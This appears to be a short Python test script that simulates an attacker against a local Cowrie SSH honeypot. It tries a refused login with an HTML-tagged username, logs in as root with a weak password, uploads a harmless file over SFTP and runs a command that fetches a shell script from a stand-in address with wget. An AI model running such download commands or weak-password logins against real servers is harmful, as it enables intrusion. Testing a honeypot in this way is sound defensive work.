"""Act like an attacker against the local Cowrie. Every address and name is made up."""
import sys

import paramiko

host, port = sys.argv[1], int(sys.argv[2])


def connect(user, password):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(host, port, user, password, allow_agent=False, look_for_keys=False, timeout=10)
    return c


try:
    connect("<b>test</b>", "no")
    sys.exit("a login that should be refused was accepted")
except paramiko.AuthenticationException:
    pass
c = connect("root", "123456")
try:
    c.exec_command("uname -a; wget http://198.51.100.2/x.sh")[1].read()
except paramiko.SSHException:
    pass  # Cowrie can hang up before paramiko has read the answer
c.close()
c = connect("root", "123456")
with c.open_sftp() as sftp, sftp.open("/tmp/made-up.bin", "w") as f:
    f.write("harmless test data")
c.close()
